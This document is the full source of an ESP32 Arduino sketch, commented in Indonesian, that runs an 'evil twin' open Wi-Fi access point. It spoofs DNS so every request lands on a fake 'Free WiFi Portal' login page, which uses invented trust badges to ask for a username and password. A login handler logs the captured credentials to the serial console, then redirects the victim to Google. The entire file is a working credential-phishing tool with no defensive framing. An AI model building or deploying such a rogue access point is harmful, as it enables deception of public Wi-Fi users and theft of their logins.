#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>

// ========== KONFIGURASI ==========
const char* evil_ssid = "FreeWifi";        
const int wifi_channel = 6;                      
const int ssid_hidden = 0;                       // 0 = VISIBLE

// DNS & Web Server
const byte DNS_PORT = 53;
DNSServer dnsServer;
WebServer server(80);

// Halaman Login 
const char* loginPage = R"rawliteral(
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
    <title>Free WiFi - Portal Autentikasi</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 'Helvetica Neue', Arial, sans-serif;
            background: #f5f7fa;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }

        /* Container Utama */
        .container {
            max-width: 480px;
            width: 100%;
            background: white;
            border-radius: 24px;
            box-shadow: 0 20px 40px rgba(0, 0, 0, 0.08), 0 4px 12px rgba(0, 0, 0, 0.05);
            overflow: hidden;
        }

        /* Header Brand */
        .brand-header {
            background: linear-gradient(135deg, #1a2a6c, #b21f1f, #fdbb4d);
            background-size: 200% 200%;
            padding: 32px 24px;
            text-align: center;
        }

        .brand-icon {
            width: 64px;
            height: 64px;
            background: rgba(255,255,255,0.2);
            border-radius: 50%;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            margin-bottom: 16px;
        }

        .brand-icon svg {
            width: 32px;
            height: 32px;
            fill: white;
        }

        .brand-header h1 {
            color: white;
            font-size: 22px;
            font-weight: 600;
            letter-spacing: -0.3px;
        }

        .brand-header p {
            color: rgba(255,255,255,0.85);
            font-size: 14px;
            margin-top: 8px;
        }

        /* Content */
        .content {
            padding: 32px 24px;
        }

        /* Info Network */
        .network-info {
            background: #f0f7ff;
            border-radius: 16px;
            padding: 16px;
            margin-bottom: 24px;
            display: flex;
            align-items: center;
            gap: 12px;
            border: 1px solid #d0e4ff;
        }

        .wifi-icon {
            width: 40px;
            height: 40px;
            background: #0066cc;
            border-radius: 12px;
            display: inline-flex;
            align-items: center;
            justify-content: center;
        }

        .wifi-icon span {
            color: white;
            font-size: 20px;
            font-weight: bold;
        }

        .network-details {
            flex: 1;
        }

        .network-name {
            font-weight: 600;
            color: #1a2a6c;
            font-size: 15px;
        }

        .network-status {
            font-size: 12px;
            color: #2e7d32;
            margin-top: 4px;
        }

        /* Form Group */
        .form-group {
            margin-bottom: 20px;
        }

        label {
            display: block;
            font-size: 13px;
            font-weight: 500;
            color: #333;
            margin-bottom: 6px;
        }

        .input-wrapper {
            position: relative;
        }

        input {
            width: 100%;
            padding: 14px 16px;
            font-size: 15px;
            border: 1.5px solid #e0e4e8;
            border-radius: 12px;
            transition: all 0.2s ease;
            background: white;
            font-family: inherit;
        }

        input:focus {
            outline: none;
            border-color: #1a2a6c;
            box-shadow: 0 0 0 3px rgba(26, 42, 108, 0.1);
        }

        /* Security Notice */
        .security-notice {
            background: #fef9e6;
            border-radius: 12px;
            padding: 12px 16px;
            margin: 20px 0;
            display: flex;
            align-items: center;
            gap: 12px;
            border-left: 4px solid #fdbb4d;
        }

        .security-notice p {
            font-size: 12px;
            color: #8a6e2b;
            line-height: 1.4;
        }

        /* Tombol */
        .btn-login {
            width: 100%;
            padding: 14px;
            background: linear-gradient(135deg, #1a2a6c, #2a3a7c);
            color: white;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: transform 0.1s ease, box-shadow 0.2s ease;
        }

        .btn-login:active {
            transform: scale(0.98);
        }

        /* Footer */
        .footer {
            padding: 20px 24px;
            background: #f8f9fa;
            border-top: 1px solid #e9ecef;
            text-align: center;
        }

        .footer p {
            font-size: 11px;
            color: #6c757d;
            line-height: 1.5;
        }

        .trust-badge {
            display: flex;
            justify-content: center;
            gap: 24px;
            margin-bottom: 12px;
        }

        .trust-badge span {
            font-size: 11px;
            color: #28a745;
        }

        /* Password Toggle */
        .password-toggle {
            position: absolute;
            right: 14px;
            top: 50%;
            transform: translateY(-50%);
            cursor: pointer;
            color: #999;
            font-size: 12px;
        }

        /* Alert */
        .error-alert {
            background: #fee;
            border-left: 4px solid #dc3545;
            padding: 12px 16px;
            border-radius: 12px;
            margin-bottom: 20px;
            display: none;
        }

        .error-alert p {
            font-size: 13px;
            color: #c62828;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="brand-header">
            <div class="brand-icon">
                <svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">
                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 3c1.66 0 3 1.34 3 3s-1.34 3-3 3-3-1.34-3-3 1.34-3 3-3zm0 14.2c-2.5 0-4.71-1.28-6-3.22.03-1.99 4-3.08 6-3.08 1.99 0 5.97 1.09 6 3.08-1.29 1.94-3.5 3.22-6 3.22z"/>
                </svg>
            </div>
            <h1>Free WiFi Portal</h1>
            <p>Autentikasi Jaringan Nirkabel</p>
        </div>

        <div class="content">
            <div class="network-info">
                <div class="wifi-icon">
                    <span>WIFI</span>
                </div>
                <div class="network-details">
                    <div class="network-name">FreeWifi</div>
                    <div class="network-status">Tersedia - Koneksi Aman</div>
                </div>
            </div>

            <div id="errorAlert" class="error-alert">
                <p>Username atau password tidak valid. Silakan coba lagi.</p>
            </div>

            <form method="POST" action="/login" id="loginForm">
                <div class="form-group">
                    <label>Username / Nomor Pelanggan</label>
                    <div class="input-wrapper">
                        <input type="text" name="username" placeholder="Masukkan username atau nomor pelanggan" required autocomplete="off">
                    </div>
                </div>

                <div class="form-group">
                    <label>Password</label>
                    <div class="input-wrapper">
                        <input type="password" name="password" id="password" placeholder="Masukkan password" required>
                        <span class="password-toggle" onclick="togglePassword()">Tampilkan</span>
                    </div>
                </div>

                <button type="submit" class="btn-login">Login & Lanjutkan</button>
            </form>
        </div>

        <div class="footer">
            <div class="trust-badge">
                <span>Enkripsi 256-bit</span>
                <span>Server Tervalidasi</span>
                <span>Privacy Protected</span>
            </div>
            <p>XV5G Technologies &copy; 2025 | Layanan Internet Cepat dan Aman</p>
            <p>Dengan melanjutkan, Anda menyetujui Kebijakan Privasi dan Ketentuan Layanan.</p>
        </div>
    </div>

    <script>
        function togglePassword() {
            var passwordInput = document.getElementById('password');
            var toggle = document.querySelector('.password-toggle');
            if (passwordInput.type === 'password') {
                passwordInput.type = 'text';
                toggle.textContent = 'Sembunyikan';
            } else {
                passwordInput.type = 'password';
                toggle.textContent = 'Tampilkan';
            }
        }

        // Redirect any error from URL parameter
        if (window.location.href.indexOf('error=1') > -1) {
            document.getElementById('errorAlert').style.display = 'block';
        }
    </script>
</body>
</html>
)rawliteral";

// Halaman sukses (redirect ke internet)
const char* successPage = R"rawliteral(
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Terhubung - FreeWifi</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: linear-gradient(135deg, #1a2a6c, #b21f1f, #fdbb4d);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
        }
        .container {
            background: white;
            border-radius: 24px;
            padding: 48px 32px;
            max-width: 400px;
            width: 90%;
            text-align: center;
            box-shadow: 0 25px 50px rgba(0,0,0,0.2);
        }
        .checkmark {
            width: 72px;
            height: 72px;
            background: #4CAF50;
            border-radius: 50%;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            margin-bottom: 24px;
        }
        .checkmark span {
            color: white;
            font-size: 40px;
            font-weight: bold;
        }
        h2 {
            color: #1a2a6c;
            margin-bottom: 12px;
        }
        p {
            color: #666;
            margin-bottom: 8px;
        }
        .redirect-note {
            font-size: 12px;
            color: #999;
            margin-top: 24px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="checkmark">
            <span>✓</span>
        </div>
        <h2>Koneksi Berhasil</h2>
        <p>Anda sekarang terhubung ke FreeWifi</p>
        <p>Mengarahkan ke halaman utama...</p>
        <div class="redirect-note">Mohon tunggu sebentar</div>
    </div>
    <script>
        setTimeout(function() {
            window.location.href = "http://www.google.com";
        }, 3000);
    </script>
</body>
</html>
)rawliteral";

void setup() {
    Serial.begin(115200);
    delay(1000);
    
    Serial.println("\n==========================================");
    Serial.println("   EVIL TWIN AP - Credential Capture");
    Serial.println("==========================================");
    Serial.print("SSID: ");
    Serial.println(evil_ssid);
    Serial.println("Mode: OPEN NETWORK (tanpa password)");
    Serial.print("Channel: ");
    Serial.println(wifi_channel);
    
    // AP tanpa password - open network
    WiFi.mode(WIFI_AP);
    WiFi.softAP(evil_ssid, NULL, wifi_channel, ssid_hidden, 4);
    
    Serial.print("AP IP Address: ");
    Serial.println(WiFi.softAPIP());
    
    // DNS Spoofing
    dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
    
    // Web Server Routes
    server.onNotFound([]() {
        server.send(200, "text/html", loginPage);
    });
    
    server.on("/", []() {
        server.send(200, "text/html", loginPage);
    });
    
    // Handler untuk menangkap username & password
    server.on("/login", HTTP_POST, []() {
        String username = "";
        String password = "";
        
        if (server.hasArg("username")) {
            username = server.arg("username");
        }
        if (server.hasArg("password")) {
            password = server.arg("password");
        }
        
        // Serial Monitor
        Serial.println("\n==========================================");
        Serial.println("CREDENTIALS CAPTURED");
        Serial.println("==========================================");
        Serial.print("USERNAME : ");
        Serial.println(username);
        Serial.print("PASSWORD : ");
        Serial.println(password);
        Serial.println("==========================================\n");
        
        // Kirim halaman sukses
        server.send(200, "text/html", successPage);
    });
    
    server.begin();
    
    Serial.println("\nEVIL TWIN AP BERJALAN");
    Serial.println("Mode: OPEN NETWORK (tanpa password)");
    Serial.println("Capturing: USERNAME + PASSWORD");
    Serial.println("==========================================\n");
}

void loop() {
    dnsServer.processNextRequest();
    server.handleClient();
    
    // Tampilkan jumlah client setiap 10 detik
    static unsigned long lastTime = 0;
    if (millis() - lastTime > 10000) {
        int clients = WiFi.softAPgetStationNum();
        if (clients > 0) {
            Serial.print("Connected clients: ");
            Serial.println(clients);
        }
        lastTime = millis();
    }
}